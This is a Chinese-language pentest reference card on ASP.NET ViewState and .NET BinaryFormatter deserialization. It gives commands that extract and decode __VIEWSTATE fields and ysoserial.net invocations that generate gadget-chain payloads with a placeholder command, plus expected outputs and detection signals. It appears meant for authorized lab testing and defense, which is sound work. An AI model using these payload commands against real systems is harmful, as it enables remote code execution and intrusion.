# .NET 反序列化与 ViewState 检查（R-WEB-40）

- 服务：.NET BinaryFormatter、LosFormatter 与 ASP.NET ViewState 反序列化线索 ｜ 端口：HTTP/HTTPS 目标端口 ｜ 动作：提取页面 `__VIEWSTATE`/生成器字段、核对序列化头，使用 Mono 下的 ysoserial.net 生成 LosFormatter/TypeConfuseDelegateMono 测试载荷，并列出 Windows/.NET Framework 专属分支 ｜ 工具：ysoserial.net v1.36、Mono 6.14.1、mcs、curl、base64、xxd、grep、sed ｜ 适用系统与版本：Kali GNU/Linux Rolling（WSL2），Mono 6.14.1、ysoserial.net v1.36；Windows 下的 .NET Framework 与 WPF gadget 分支未在本机验证，标为文档核对 ｜ 前提：仅在自有或已明确授权的站点与本地隔离靶场测试；ViewState 通常受 machineKey 校验/加密保护，能解码或生成格式不代表目标接受；禁止向生产系统投递命令执行载荷 ｜ 占位符：`<PAGE_URL>`、`<VIEWSTATE_FILE>`、`<YSO_NET_DIR>`、`<COMMAND>`、`<PAYLOAD_FILE>`、`<DOTNET_SAMPLE_CS>`、`<DOTNET_SAMPLE_EXE>` ｜ 证据状态：靶场实测

## ViewState 与序列化头

`curl -sS <PAGE_URL> | grep -o 'name="__VIEWSTATE"[^>]*value="[^"]*"' | sed -E 's/.*value="([^"]*)".*/\1/' | base64 -d | xxd -l 16`
条件：需要从授权页面提取 `__VIEWSTATE` 并检查解码后的二进制头时使用；页面可能把属性顺序写成 `value` 在前或拆分为多行，提取前应先查看原始 HTML。
作用：本地模拟页面解码后以 `ff01 0000...` 开头（ViewState 常见 `ff01` 前缀）；空输出可能是页面无该字段、正则不匹配或 Base64 非法，不代表 ViewState 不存在。
`curl -sS <PAGE_URL> | grep -o 'name="__VIEWSTATEGENERATOR"[^>]*value="[^"]*"' | head -n 1`
条件：需要确认页面是否包含 `__VIEWSTATEGENERATOR`，判断是否为 ASP.NET WebForms 或 ViewState 结构时使用。
作用：本地模拟页面返回生成器隐藏字段；该字段存在只说明页面使用 WebForms，生成器值与服务器端配置是否匹配仍需结合请求/响应核对。
`curl -sS <PAGE_URL> | grep -o 'name="__EVENTVALIDATION"' | head -n 1`
条件：需要检查页面是否存在 `__EVENTVALIDATION` 等视图状态校验字段时使用。
作用：本地模拟页面不存在该字段时输出为空；若真实页面存在该字段，应与 `__VIEWSTATEGENERATOR`、页面隐藏字段列表和 machineKey 配置一起分析，不能仅凭字段存在推断校验强度。
`curl -sS <PAGE_URL> | grep -o 'name="__VIEWSTATE"[^>]*value="[^"]*"' | sed -E 's/.*value="([^"]*)".*/\1/' | base64 -d > <VIEWSTATE_FILE> && xxd -l 16 <VIEWSTATE_FILE>`
条件：需要保存解码后的 ViewState 二进制以便离线比较请求长度和头部时使用；只保存授权测试页面的返回内容。
作用：本地模拟页写出 ViewState 二进制并显示 `ff01 0000...` 头；保存的字节可用于确认格式，但不能替代对 MAC、加密方式、machineKey 与页面键值的检查。

## BinaryFormatter 与 ysoserial.net

`mcs -out:<DOTNET_SAMPLE_EXE> <DOTNET_SAMPLE_CS> && mono <DOTNET_SAMPLE_EXE>`
条件：需要生成一个本地无害的 .NET BinaryFormatter 序列化基线样本，观察序列化头格式时使用；`<DOTNET_SAMPLE_CS>` 为自制 `BinaryFormatter.Serialize` 样例源码，`<DOTNET_SAMPLE_EXE>` 为编译输出。
作用：本机 Mono/mcs 样本输出 `len=117 hex=0001000000ffffff`，Base64 以 `AAEAAAD/////AQ...` 开头；该头用于区分 .NET BinaryFormatter 与 Java 的 `aced0005`，不代表目标接受该对象图。
`mono <YSO_NET_DIR>/Release/ysoserial.exe --help | head -n 25`
条件：已准备 ysoserial.net v1.36 并确认 Mono 可执行路径时使用；本机在 Mono 6.14.1 下成功显示帮助。
作用：列出可用 formatter（如 `LosFormatter`、`BinaryFormatter`、`Json.Net`）和 gadget 名称；具体可用性受 Mono 与 Windows/.NET Framework 程序集影响。
`mono <YSO_NET_DIR>/Release/ysoserial.exe -f LosFormatter -g TypeConfuseDelegateMono -c '<COMMAND>' -o base64 > <PAYLOAD_FILE>`
条件：仅在授权本地隔离靶场或明确允许的测试环境使用；Linux/Mono 选用 `TypeConfuseDelegateMono` 与 `LosFormatter`，`<COMMAND>` 为无害测试命令。
作用：本机返回码 0，输出约 5468 字符的 Base64；解码后以 `ff012080200001000000ffffffff0100` 开头，呈 LosFormatter/ViewState 风格。它是格式与生成验证，不能证明目标 ViewState 的 machineKey、MAC 或加密配置允许接受。
`wc -c <PAYLOAD_FILE> && base64 -d <PAYLOAD_FILE> | xxd -l 24`
条件：需要确认 Mono 生成的 LosFormatter 载荷不是错误文本，并核对解码后的前 24 字节时使用。
作用：本机输出载荷字符数与解码头 `ff01 2080 2000 0100 0000 ffff ffff 0100`；若解码失败或出现文本异常，应检查 stdout/stderr 是否有 Mono 程序集加载错误。
`<YSO_NET_DIR>\Release\ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "<COMMAND>" -o base64`
条件：在 Windows/.NET Framework 环境中，目标使用 BinaryFormatter 且具备匹配依赖时按上游文档生成；本机 Mono 环境对该 gadget 抛出 `System.NullReferenceException`，本命令标为文档核对。
作用：上游文档给出 BinaryFormatter 与 TypeConfuseDelegate 组合；Windows/.NET Framework 运行需要对应程序集与目标版本匹配，Card 不把 Mono 失败当作该 gadget 本身无效。

## 预期输出与失败分支

- 本地实测覆盖 ViewState 字段提取、`ff01` 解码头、`__VIEWSTATEGENERATOR`/`__EVENTVALIDATION` 字段检查、Mono 编译 BinaryFormatter 样本头、ysoserial.net v1.36 帮助、LosFormatter + TypeConfuseDelegateMono 的 Base64 生成与解码头检查。
- 常见失败包括页面没有 `__VIEWSTATE`/属性顺序变化导致正则不匹配、非法 Base64 解码报错、Mono 缺少 Windows 程序集（`TypeConfuseDelegate` 报 `System.NullReferenceException`，`TextFormattingRunProperties` 报 `PresentationCore` 缺失，`Json.Net` + `ObjectDataProvider` 报 `PresentationFramework` 缺失）、目标使用加密或 MAC 保护 ViewState、请求被 WAF 拦截。
- ViewState 常包含 MAC（可能还有加密）保护；仅能解码或能构造 `ff01` 开头字节，不能说明目标会接受篡改后的 ViewState。应核对页面生成的 `__VIEWSTATE`、`__VIEWSTATEGENERATOR`、`__EVENTVALIDATION`、站点配置与响应差异，且只在授权测试环境验证。
- `mcs`、Mono、Windows/.NET Framework 和 ysoserial.net 版本会导致 gadget 可用性差异；缺少依赖或出现程序集加载错误时，应保留原始错误并按环境分支记录。

## 对应检测观测

- Web/应用日志中出现异常的 `__VIEWSTATE`/`__EVENTVALIDATION` 长度或格式变化、ViewState 反序列化异常、MAC 校验失败、`ViewStateException`、事件验证错误与重复的 500 响应，可作为线索。
- 上传或提交以 `ff01`、`AAEAAAD` 开头或明显不符合页面原长度的 ViewState/二进制序列化数据；WAF 对 Base64 序列化载荷、异常隐藏字段长度和类型名称的命中。
- 主机侧出现异常 `w3wp.exe`/Mono 进程加载非常规程序集、临时文件、子进程或出站连接；Windows 事件日志、IIS/ASP.NET 错误日志与请求审计时间线应联合核对。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地隔离环境使用 Mono 6.14.1、mcs、ysoserial.net v1.36、curl 与模拟 ASP.NET 页面实测 ViewState 提取、BinaryFormatter 样本头、帮助和 LosFormatter/TypeConfuseDelegateMono 载荷生成。
- ysoserial.net 按上游许可发布，Mono 按其上游许可发布；Windows 下的 .NET Framework 与 WPF 专属 gadget 只作文档核对，依赖程序集和目标 ViewState 配置以实际环境为准。
- 卡片不包含真实目标、真实 machineKey、真实命令执行载荷或生产测试结果。
